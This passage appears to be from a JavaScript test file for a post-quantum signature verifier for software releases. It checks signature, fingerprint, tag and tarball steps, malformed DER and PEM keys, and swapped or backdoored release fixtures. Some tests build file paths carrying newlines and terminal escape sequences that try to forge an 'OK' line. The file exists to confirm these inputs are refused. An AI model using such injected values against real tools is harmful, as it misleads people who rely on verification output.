  expectCli('neither --sigstore-bundle nor --no-sigstore is a usage error (exit 2)', args({}, []), 2, 'the documented check needs the Sigstore bundle', { usage: true });
  expectCli('both --sigstore-bundle and --no-sigstore is a usage error', args({}, ['--no-sigstore', '--sigstore-bundle', temp('{}', 'b.json')]), 2, 'not both', { usage: true });
  expectCli('a Sigstore bundle that is not JSON cannot be judged (exit 2)', argsRel({}, ['--sigstore-bundle', temp('not json', 'b.json')]), 2, 'verify-pq: MALFORMED, step 9 (Sigstore)');
  expectCli('an unreadable Sigstore bundle is reported (exit 2)', args({}, ['--sigstore-bundle', join(work, 'no-bundle')]), 2, 'cannot read --sigstore-bundle');

  const missing = expectCli(
    'a missing signature file fails with exit 1',
    args({ '--signature': join(work, 'RELEASE-STATEMENT.slhdsa') }),
    1,
    'verify-pq: FAILED, step 3 (signature)'
  );
  check('  and says a release without a signature is not a release', missing.stderr.includes('a release without a signature is not a release'));
  expectCli('a signature path that is a directory fails with exit 1', args({ '--signature': work }), 1, 'verify-pq: FAILED, step 3 (signature)');
  expectCli('the attacker case fails at the fingerprint step (exit 1)', args({ '--key': fixture('slhdsa-sha2-256s-d.pub.pem'), '--signature': fixture('release-v9.9.9.statement.d.slhdsa') }), 1, 'verify-pq: FAILED, step 2 (fingerprint)');
  expectCli(
    'the replay case fails at the tag step (exit 1)',
    args({
      '--statement': fixture('release-v9.9.8.statement'),
      '--signature': fixture('release-v9.9.8.statement.c.slhdsa'),
      '--manifest': fixture('release-v9.9.8-SHA256SUMS.txt'),
      '--tarball': fixture('keymaker-v9.9.8.tar.gz'),
    }),
    1,
    'verify-pq: FAILED, step 5 (tag)'
  );
  expectCli('a wrong repository fails at step 6 (exit 1)', args({ '--repository': 'someone-else/Keymaker-v2' }), 1, 'verify-pq: FAILED, step 6 (repository)');
  expectCli('a swapped manifest fails at step 7 (exit 1)', args({ '--manifest': fixture('release-v9.9.8-SHA256SUMS.txt') }), 1, 'verify-pq: FAILED, step 7 (SHA256SUMS)');
  expectCli('a swapped tarball fails at step 8 (exit 1)', args({ '--tarball': fixture('keymaker-v9.9.8.tar.gz') }), 1, 'verify-pq: FAILED, step 8 (tarball)');
  // S-03 through the command line: a statement signed for the genuine manifest
  // and a backdoored tarball whose own SHA256SUMS agrees with its own files.
  expectCli(
    'S-03: a validly signed statement over the genuine manifest and a swapped tarball fails at step 8 (exit 1)',
    argsRel({
      '--statement': temp(attackVariant.statement, 'attack.statement'),
      '--signature': temp(attackVariant.signature, 'attack.slhdsa'),
      '--tarball': temp(attackVariant.tarball, 'attack.tar.gz'),
    }),
    1,
    'verify-pq: FAILED, step 8 (tarball): the tarball is not the tarball of the given SHA256SUMS'
  );
  expectCli('the release as release.yml packs it (SHA256SUMS.sigstore inside) passes with --no-sigstore (exit 0)', argsRel({
    '--statement': temp(REL.statement, 'full.statement'),
    '--signature': temp(REL.signature, 'full.slhdsa'),
    '--tarball': temp(REL.tarball, 'full.tar.gz'),
  }), 0, "the tarball's regular files are the 4 files of SHA256SUMS");
  // The frozen full-success vector (tag v9.9.7). Its tarball was written by GNU
  // tar 1.35 and gzip 1.12 with the flags of release.yml and has been committed
  // as bytes, so it is a promise that a container written on that day still
  // passes the reading of step 8 however the reader changes. The tests above
  // build their releases in memory; this is the one that was not.
  {
    const PF = {
      statement: fixture('release-v9.9.7.statement'),
      signature: fixture('release-v9.9.7.statement.f.slhdsa'),
      key: fixture('slhdsa-sha2-256s-f.pub.pem'),
      manifest: fixture('release-v9.9.7-SHA256SUMS.txt'),
      tarball: fixture('keymaker-v9.9.7.tar.gz'),
    };
    const FP_F = sha256(rawKeyFromPem(readFixture('slhdsa-sha2-256s-f.pub.pem'), 64).der);
    const frozen = (overrides = {}) =>
      args(
        {
          '--statement': PF.statement,
          '--signature': PF.signature,
          '--key': PF.key,
          '--fingerprint': FP_F,
          '--tag': 'v9.9.7',
          '--manifest': PF.manifest,
          '--tarball': PF.tarball,
          ...overrides,
        },
        ['--no-sigstore']
      );
    check(
      'the frozen v9.9.7 tarball is a real gzip of a GNU tar (magic 1f 8b, no stored name) and holds a name over 100 bytes',
      (() => {
        const bytes = readFixture('keymaker-v9.9.7.tar.gz');
        return bytes[0] === 0x1f && bytes[1] === 0x8b && bytes[3] === 0 && readFixture('release-v9.9.7-SHA256SUMS.txt').toString().split('\n').some((l) => l.length > 64 + 2 + 100 - 16);
      })()
    );
    check(
      'the frozen signature is valid under its own key by the library and by node:crypto (when node can)',
      slh_dsa_sha2_256s.verify(
        readFixture('release-v9.9.7.statement.f.slhdsa'),
        readFixture('release-v9.9.7.statement'),
        rawKeyFromPem(readFixture('slhdsa-sha2-256s-f.pub.pem'), 64).key,
        { context: new Uint8Array(0) }
      ) === true &&
        (!NODE_SLH_DSA || nodeVerdict(readFixture('slhdsa-sha2-256s-f.pub.pem'), readFixture('release-v9.9.7.statement'), readFixture('release-v9.9.7.statement.f.slhdsa')) === true)
    );
    check(
      'the frozen tarball is read to the 5 files of its manifest',
      ranGuarded(() => checkReleaseTarball({ tarball: readFixture('keymaker-v9.9.7.tar.gz'), manifest: readFixture('release-v9.9.7-SHA256SUMS.txt'), tag: 'v9.9.7' })) === 5
    );
    expectCli(
      'the frozen v9.9.7 release passes every step but Sigstore, step 8 included (exit 0)',
      frozen(),
      0,
      "the tarball's regular files are the 5 files of SHA256SUMS"
    );
    const flippedTar = Buffer.from(readFixture('keymaker-v9.9.7.tar.gz'));
    flippedTar[flippedTar.length - 12] ^= 1;
    expectCli('the frozen release with one byte of its tarball flipped fails at step 8 (exit 1)', frozen({ '--tarball': temp(flippedTar, 'flipped-v977.tar.gz') }), 1, 'verify-pq: FAILED, step 8 (tarball)');
    expectCli('the frozen release with the v9.9.9 manifest fails at step 7 (exit 1)', frozen({ '--manifest': P.manifest }), 1, 'verify-pq: FAILED, step 7 (SHA256SUMS)');
    expectCli('the frozen release under the wrong expected fingerprint fails (exit 1)', frozen({ '--fingerprint': FP_C }), 1, 'verify-pq: FAILED, step 2 (fingerprint)');
  }
  expectCli(
    'a genuine tarball of the same manifest that is not the one the statement names fails at the hash comparison (exit 1)',
    argsRel({ '--tarball': temp(gzipSync(packRelease({ files: REL_FILES, manifest: REL_MANIFEST, bundle: null, compress: false }), { level: 1 }), 'other-level.tar.gz') }),
    1,
    'verify-pq: FAILED, step 8 (tarball): SHA-256 of the given tarball is'
  );
  expectCli('a flipped statement byte fails at step 3 (exit 1)', args({ '--statement': temp(flippedST9) }), 1, 'verify-pq: FAILED, step 3 (signature)');
  expectCli('a wrong key (D\'s signature under C) fails at step 3', args({ '--signature': fixture('release-v9.9.9.statement.d.slhdsa') }), 1, 'verify-pq: FAILED, step 3 (signature)');
  expectCli('the same-length SHAKE signature fails at step 3', args({ '--signature': fixture('release-v9.9.9.statement.e-shake.slhdsa') }), 1, 'verify-pq: FAILED, step 3 (signature)');

  expectCli('a missing --fingerprint is a usage error (exit 2)', args({ '--fingerprint': null }), 2, '--fingerprint is required', { usage: true });
  expectCli('an uppercase --fingerprint is a usage error', args({ '--fingerprint': FP_C.toUpperCase() }), 2, 'expected fingerprint is required', { usage: true });
  expectCli('a missing --tag is a usage error', args({ '--tag': null }), 2, '--tag is required', { usage: true });
  expectCli('an invalid --tag is a usage error', args({ '--tag': 'v9.9' }), 2, 'expected tag', { usage: true });
  expectCli('an invalid --repository is a usage error', args({ '--repository': 'no-slash' }), 2, 'expected repository', { usage: true });
  expectCli('an unknown argument is a usage error', [...args(), '--fast'], 2, 'unknown argument', { usage: true });
  expectCli('a repeated flag is a usage error', [...args(), '--tag', 'v9.9.9'], 2, '--tag given more than once', { usage: true });
  expectCli('--no-sigstore given twice is a usage error', args({}, ['--no-sigstore', '--no-sigstore']), 2, '--no-sigstore given more than once', { usage: true });
  expectCli('a flag with no value is a usage error', ['--statement'], 2, '--statement needs a value', { usage: true });
  expectCli('the old positional form is refused (no fingerprint, no statement)', [fixture('manifest.txt'), fixture('slhdsa-sha2-256s-a.sig'), fixture('slhdsa-sha2-256s-a.pub.pem')], 2, 'unknown argument', { usage: true });
  expectCli('--help prints usage with exit 2 (it is not a verification)', ['--help'], 2, 'usage:', { usage: true });
  expectCli('no arguments prints usage', [], 2, '--statement is required', { usage: true });

  expectCli('a missing statement is reported (exit 2)', args({ '--statement': join(work, 'does-not-exist') }), 2, 'cannot read --statement');
  expectCli('a missing manifest is reported', args({ '--manifest': join(work, 'does-not-exist') }), 2, 'cannot read --manifest');
  expectCli('a missing tarball is reported', args({ '--tarball': join(work, 'does-not-exist') }), 2, 'cannot read --tarball');
  expectCli('a missing key file is reported', args({ '--key': join(work, 'does-not-exist') }), 2, 'cannot read --key');

  // The output stays one line with no control bytes, whatever a path or a
  // bundle carries. A newline in a path must not start a second line that
  // reads "verify-pq: OK", and a terminal escape must not reach the terminal.
  const forgedLine = 'verify-pq: OK, all 9 steps passed';
  const newlinePath = expectCli(
    'a path holding a newline stays on one line',
    args({ '--manifest': join(work, `x\n${forgedLine}`) }),
    2,
    'cannot read --manifest'
  );
  check('  and no output line starts "verify-pq: OK"', !newlinePath.lines.some((l) => l.startsWith('verify-pq: OK')), newlinePath.lines.join(' | '));
  check('  and the newline is shown as one space', newlinePath.stderr.includes(`x ${forgedLine}`), JSON.stringify(newlinePath.stderr));
  const ESC = '\x1b';
  const escapePath = expectCli(
    'a path holding terminal escapes is reported without them',
    args({ '--manifest': join(work, `x${ESC}[2K${ESC}[G${forgedLine}`) }),
    2,
    'cannot read --manifest'
  );
  check('  and stderr carries no control byte', !/[\x00-\x09\x0b-\x1f\x7f-\x9f]/.test(escapePath.stderr), JSON.stringify(escapePath.stderr));
  const escapeBundle = expectCli(
    'a non-JSON bundle holding terminal escapes is reported without them',
    argsRel({}, ['--sigstore-bundle', temp(`x${ESC}[2K${ESC}[Gverify-pq: OK`, 'esc.sigstore')]),
    2,
    'verify-pq: MALFORMED, step 9 (Sigstore)'
  );
  check('  and stderr carries no control byte (the JSON error quotes the bundle)', !/[\x00-\x09\x0b-\x1f\x7f-\x9f]/.test(escapeBundle.stderr), JSON.stringify(escapeBundle.stderr));

  // ---- The low-level signature check (manifest.txt vectors) ----

  console.log('\nLow-level signature check (exported verifyPqSignature)\n');

  const api = verifyPqSignature({ manifest: MANIFEST, signature: SIG_A, publicKeyPem: PEM_A.toString('utf8') });
  check(
    'exported verifyPqSignature accepts the good vector with the same fingerprint',
    api.valid === true && api.fingerprint === sha256(A.der),
    JSON.stringify(api)
  );
  const apiBad = verifyPqSignature({ manifest: MANIFEST, signature: SIG_B, publicKeyPem: PEM_A.toString('utf8') });
  check('exported verifyPqSignature rejects the wrong key', apiBad.valid === false, JSON.stringify(apiBad));

  /** The exported check must reject, with a reason containing `fragment`. */
  const expectReject = (name, manifest, signature, fragment) => {
    const r = verifyPqSignature({ manifest, signature, publicKeyPem: PEM_A.toString('utf8') });
    check(name, r.valid === false && r.reason.includes(fragment), `want ${JSON.stringify(fragment)}: ${JSON.stringify(r)}`);
  };
  const flipped = Buffer.from(MANIFEST);
  flipped[Math.floor(flipped.length / 2)] ^= 0x01;
  expectReject('rejects a manifest with one byte flipped', flipped, SIG_A, 'does not verify against this manifest');
  expectReject('rejects a manifest with a newline appended', Buffer.concat([MANIFEST, Buffer.from('\n')]), SIG_A, 'does not verify');
  expectReject('rejects a signature by a second 256s key (wrong key)', MANIFEST, SIG_B, 'does not verify');
  const sigFlipped = Buffer.from(SIG_A);
  sigFlipped[1000] ^= 0x80;
  expectReject('rejects a signature with one byte flipped', MANIFEST, sigFlipped, 'does not verify');
  expectReject('rejects a truncated signature (last byte dropped)', MANIFEST, SIG_A.subarray(0, SIG_A.length - 1), 'signature is 29791 bytes');
  expectReject('rejects a signature with a byte appended', MANIFEST, Buffer.concat([SIG_A, Buffer.from([0])]), 'signature is 29793 bytes');
  expectReject('rejects an empty signature', MANIFEST, Buffer.alloc(0), 'signature is 0 bytes');
  expectReject('rejects a 128s signature presented under the 256s key', MANIFEST, SIG_128S, '7856 is the SLH-DSA-128s size');

  let threw = null;
  try {
    verifyPqSignature({ manifest: MANIFEST, signature: SIG_128S, publicKeyPem: PEM_128S.toString('utf8') });
  } catch (error) {
    threw = error;
  }
  check('exported verifyPqSignature throws MalformedInput for a 128s key', threw instanceof MalformedInput, String(threw));

  // ---- Key refusals through the CLI: step 1, exit 2 ----

  console.log('\nRefuses the key at step 1 (exit 2)\n');

  expectCli('refuses a 128s public key', args({ '--key': fixture('slhdsa-sha2-128s.pub.pem') }), 2, 'public key is SLH-DSA-SHA2-128s');
  expectCli('refuses the SHAKE-256s key E', args({ '--key': fixture('slhdsa-shake-256s-e.pub.pem') }), 2, 'public key is SLH-DSA-SHAKE-256s');

  // RFC 9909 Appendix C.1, the published example id-slh-dsa-sha2-128s key.
  // An outside vector: it checks the parser against the RFC's own bytes, not
  // only against keys this project encoded.
  const rfcExample =
    '-----BEGIN PUBLIC KEY-----\n' +
    'MDAwCwYJYIZIAWUDBAMUAyEAK4EJ7Hd8qk4fAkzPz5SX2ZGAUJKA9CVq8rB6+AKJ\n' +
    'tJQ=\n' +
    '-----END PUBLIC KEY-----\n';
  expectCli(
    'refuses the RFC 9909 Appendix C.1 example key (128s)',
    args({ '--key': temp(rfcExample, 'rfc.pem') }),
    2,
    'public key is SLH-DSA-SHA2-128s'
  );

  // DER built from parts, so each mutation changes one thing and keeps every
  // length consistent. The builder is first shown to reproduce key A exactly.
  const tlv = tlvOf;
  const SIG_ALGS = SIG_ALGS_OID;
  const spki = ({ oid = Buffer.from([...SIG_ALGS, 24]), params = Buffer.alloc(0), unused = 0, key = A.key, inside = Buffer.alloc(0) } = {}) =>
    tlv(
      0x30,
      Buffer.concat([
        tlv(0x30, Buffer.concat([tlv(0x06, oid), params])),
        tlv(0x03, Buffer.concat([Buffer.from([unused]), key])),
        inside,
      ])
    );
  const pemOf = pemFor;
  const derKey = (der, name) => temp(pemOf(der), `${name}.pem`);

  check('the DER builder reproduces key A byte for byte', spki().equals(A.der));
  check('the DER builder reproduces key C byte for byte', spkiOf(C.key).equals(C.der) && spki({ key: C.key }).equals(C.der));

  const refuseDer = (name, der, fragment) => expectCli(name, args({ '--key': derKey(der, 'k') }), 2, fragment);

  refuseDer(
    'refuses key A under the SLH-DSA-SHAKE-256s OID',
    spki({ oid: Buffer.from([...SIG_ALGS, 30]) }),
    'public key is SLH-DSA-SHAKE-256s'
  );
  refuseDer(
    'refuses key A under the SLH-DSA-SHA2-256f OID',
    spki({ oid: Buffer.from([...SIG_ALGS, 25]) }),
    'public key is SLH-DSA-SHA2-256f'
  );
  refuseDer(
    'refuses a non-SLH-DSA OID (ML-DSA-87, 2.16.840.1.101.3.4.3.19)',
    spki({ oid: Buffer.from([...SIG_ALGS, 19]) }),
    'OID 2.16.840.1.101.3.4.3.19'
  );
  refuseDer(
    'refuses an OID that ends in 24 under a different arc (2.16.840.1.101.3.4.2.24)',
    spki({ oid: Buffer.from([0x60, 0x86, 0x48, 0x01, 0x65, 0x03, 0x04, 0x02, 24]) }),
    'OID 2.16.840.1.101.3.4.2.24'
  );
  refuseDer(
    'refuses an OID with an extra arc (2.16.840.1.101.3.4.3.24.1)',
    spki({ oid: Buffer.from([...SIG_ALGS, 24, 1]) }),
    'OID 2.16.840.1.101.3.4.3.24.1'
  );
  refuseDer('refuses a 63-byte key under the 256s OID', spki({ key: A.key.subarray(0, 63) }), 'public key is 63 bytes');
  refuseDer(
    'refuses a 65-byte key under the 256s OID',
    spki({ key: Buffer.concat([A.key, Buffer.from([0])]) }),
    'public key is 65 bytes'
  );
  refuseDer('refuses a 32-byte key under the 256s OID', spki({ key: K128.key }), 'public key is 32 bytes');
  refuseDer(
    'refuses AlgorithmIdentifier parameters (NULL present)',
    spki({ params: Buffer.from([0x05, 0x00]) }),
    'parameters'
  );
  refuseDer('refuses a BIT STRING with unused bits', spki({ unused: 1 }), 'unused bits');
  refuseDer(
    'refuses a trailing byte after the SubjectPublicKeyInfo',
    Buffer.concat([A.der, Buffer.from([0])]),
    'trailing byte(s) after the SubjectPublicKeyInfo'
  );
  refuseDer(
    'refuses an extra element inside the SubjectPublicKeyInfo, after the key',
    spki({ inside: Buffer.from([0x05, 0x00]) }),
    'inside the SubjectPublicKeyInfo'
  );
  refuseDer('refuses a truncated DER (last byte dropped)', A.der.subarray(0, A.der.length - 1), 'runs past');
  refuseDer(
    'refuses a non-minimal DER length (0x81 0x50)',
    Buffer.concat([Buffer.from([0x30, 0x81, 0x50]), A.der.subarray(2)]),
    'non-minimal length'
  );
  refuseDer(
    'refuses an indefinite DER length',
    Buffer.concat([Buffer.from([0x30, 0x80]), A.der.subarray(2), Buffer.from([0, 0])]),
    'indefinite length'
  );
  refuseDer('refuses a SET where the SEQUENCE belongs', Buffer.concat([Buffer.from([0x31]), A.der.subarray(1)]), 'expected SEQUENCE');

  // ---- PEM ----

  const pemA = PEM_A.toString('utf8');
  const refusePem = (name, text, fragment) => expectCli(name, args({ '--key': temp(text, 'k.pem') }), 2, fragment);

  refusePem('refuses an empty key file', '', 'key file is empty');
  refusePem('refuses raw DER in place of PEM', A.der, 'not PEM text');
  refusePem('refuses a file with no PEM block', 'hello\n', 'no PEM BEGIN line');
  refusePem('refuses a PEM block with a different label', pemOf(A.der, 'CERTIFICATE'), 'found -----BEGIN CERTIFICATE-----');
  refusePem('refuses two PUBLIC KEY blocks in one file', pemA + pemA, 'more than one PEM block');
  refusePem('refuses text before the BEGIN line', `comment\n${pemA}`, 'text before the PEM BEGIN line');
  // White space in front of the BEGIN line is text before it. OpenSSL refuses
  // such a file, so accepting it would make the two verifiers disagree.
  refusePem('refuses spaces in front of the BEGIN line', `   ${pemA}`, 'text before the PEM BEGIN line');
  refusePem('refuses a tab in front of the BEGIN line', `\t${pemA}`, 'text before the PEM BEGIN line');
  refusePem('refuses blank lines and then a space in front of the BEGIN line', `\n\n ${pemA}`, 'text before the PEM BEGIN line');
  if (NODE_SLH_DSA) {
    check('  node:crypto refuses spaces in front of the BEGIN line too', nodeVerdict(`   ${pemA}`, MANIFEST, SIG_A) === false);
    check('  node:crypto accepts blank lines before the block', nodeVerdict(`\n\n${pemA}`, MANIFEST, SIG_A) === true);
  }
  // Boundaries that stay accepted (key C, so the good arguments verify).
  const pemCText = R.pem;
  expectCli('accepts blank lines before the BEGIN line', argsRel({ '--key': temp(`\n\r\n${pemCText}`, 'lead.pem') }), 0, 'verify-pq: OK');
  expectCli('accepts trailing white space after the END line', argsRel({ '--key': temp(`${pemCText} \t\n\n`, 'trail.pem') }), 0, 'verify-pq: OK');
  refusePem('refuses text after the END line', `${pemA}trailing\n`, 'text after the PEM END line');
  refusePem('refuses a missing END line', pemA.replace('-----END PUBLIC KEY-----\n', ''), 'no matching -----END PUBLIC KEY-----');
  refusePem('refuses a PEM block with no body', '-----BEGIN PUBLIC KEY-----\n-----END PUBLIC KEY-----\n', 'no body');
  refusePem('refuses a non-base64 character in the body', pemA.replace('MFAw', 'MF*w'), 'not valid base64');
  refusePem('refuses a space inside a base64 line', pemA.replace('MFAw', 'MF Aw'), 'not valid base64');
  // The last quantum of key A is "bw==": 'w' carries four padding bits that
  // must be zero. 'x' sets one, and Node decodes both to the same byte.
  check('key A ends in a quantum with padding bits ("bw==")', pemA.includes('bw==\n'));
  refusePem('refuses non-canonical base64 padding bits', pemA.replace('bw==', 'bx=='), 'non-canonical base64');

  // ---- The statement builder CLI ----

  console.log('\nStatement builder CLI (exit 2 on any invalid input)\n');

  const buildArgs = (overrides = {}) => {
    const base = {
      '--repository': DEFAULT_REPOSITORY,
      '--tag': 'v9.9.9',
      '--commit': '9'.repeat(40),
      '--manifest': P.manifest,
      '--tarball': P.tarball,
      ...overrides,
    };
    return ['build', ...Object.entries(base).filter(([, v]) => v !== null).flat()];
  };
  const runBuild = (a) => {
    const r = spawnSync(process.execPath, [STATEMENT_CLI, ...a]);
    return { status: r.status, stdout: r.stdout, stderr: r.stderr.toString('utf8') };
  };
  const builtByCli = runBuild(buildArgs());
  check(
    'build writes exactly the v9.9.9 statement fixture to stdout (exit 0)',
    builtByCli.status === 0 && Buffer.from(builtByCli.stdout).equals(ST9) && builtByCli.stderr === '',
    `exit ${builtByCli.status}, stderr ${builtByCli.stderr.trim()}`
  );
  const refuseBuild = (name, a, fragment) => {
    const r = runBuild(a);
    const errLines = r.stderr.split('\n').filter((l) => l !== '');
    check(
      `build refuses ${name}`,
      r.status === 2 && r.stdout.length === 0 && errLines.length === 1 && r.stderr.startsWith('pq-statement: ERROR,') && r.stderr.includes(fragment),
      `exit ${r.status}, stdout ${r.stdout.length} bytes, stderr: ${r.stderr.trim()}`
    );
  };
  refuseBuild('an uppercase commit', buildArgs({ '--commit': '9'.repeat(39) + 'A' }), 'commit must be');
  refuseBuild('a tag with a leading zero', buildArgs({ '--tag': 'v9.09.9' }), '--tag must be');
  refuseBuild('a repository with no slash', buildArgs({ '--repository': 'Keymaker-v2' }), 'repository must be');
  // Section 11.1, "File names": the name of the path is not checked.
  const renamed = temp(TAR9, 'downloaded (1).tar.gz');
  const builtRenamed = runBuild(buildArgs({ '--tarball': renamed }));
  check(
    'build hashes the bytes of a tarball saved under another name and does not check the name',
    builtRenamed.status === 0 && Buffer.from(builtRenamed.stdout).equals(ST9),
    `exit ${builtRenamed.status}, stderr ${builtRenamed.stderr.trim()}`
  );
  const wrongTarball = runBuild(buildArgs({ '--tarball': fixture('keymaker-v9.9.8.tar.gz') }));
  check(
    'build over the wrong tag\'s tarball gives a statement with that tarball\'s hash (the verifier then fails it)',
    wrongTarball.status === 0 && Buffer.from(wrongTarball.stdout).toString('latin1').includes(`tarball-sha256: ${sha256(TAR8)}\n`)
  );
  refuseBuild('an unreadable manifest', buildArgs({ '--manifest': join(work, 'does-not-exist') }), 'cannot read --manifest');
  const tarDir = mkdtempSync(join(work, 'tar-'));
  refuseBuild('an unreadable tarball', buildArgs({ '--tarball': join(tarDir, 'keymaker-v9.9.9.tar.gz') }), 'cannot read --tarball');
  refuseBuild('a missing flag', buildArgs({ '--commit': null }), '--commit is required');
  refuseBuild('an unknown flag', [...buildArgs(), '--sign', 'x'], 'unknown argument');
  refuseBuild('a repeated flag', [...buildArgs(), '--tag', 'v9.9.9'], 'more than once');
  refuseBuild('a missing subcommand', buildArgs().slice(1), 'build subcommand');
} finally {
  rmSync(work, { recursive: true, force: true });
}

// ---- 9. The library stays out of the app ----

console.log('\nBundle boundary\n');

// The app has no public-key cryptography (tests/browser/no-asymmetric-crypto
// .spec.ts). This library is for release tooling only. Nothing under src/
// may import it, and it stays a devDependency so a production install of the
// app does not carry it.
function walk(dir) {
  const out = [];
  for (const name of readdirSync(dir)) {
    const p = join(dir, name);
    if (statSync(p).isDirectory()) out.push(...walk(p));
    else out.push(p);
  }
  return out;
}
const importers = walk(join(ROOT, 'src')).filter((p) => readFileSync(p, 'utf8').includes('@noble/post-quantum'));
check('nothing under src/ references @noble/post-quantum', importers.length === 0, importers.join(', '));
const pkg = JSON.parse(readFileSync(join(ROOT, 'package.json'), 'utf8'));
check(
  '@noble/post-quantum is an exactly pinned devDependency, not a dependency',
  !pkg.dependencies?.['@noble/post-quantum'] && /^\d+\.\d+\.\d+$/.test(pkg.devDependencies?.['@noble/post-quantum'] ?? ''),
  `dependencies: ${pkg.dependencies?.['@noble/post-quantum']}, devDependencies: ${pkg.devDependencies?.['@noble/post-quantum']}`
);

console.log('');
if (skips) console.log(`${skips} check(s) SKIPPED: the second implementation did not run.`);
if (failures) {
  console.log(`${failures} check(s) failed.`);
  process.exit(1);
}
console.log('All PQ signature checks passed.');
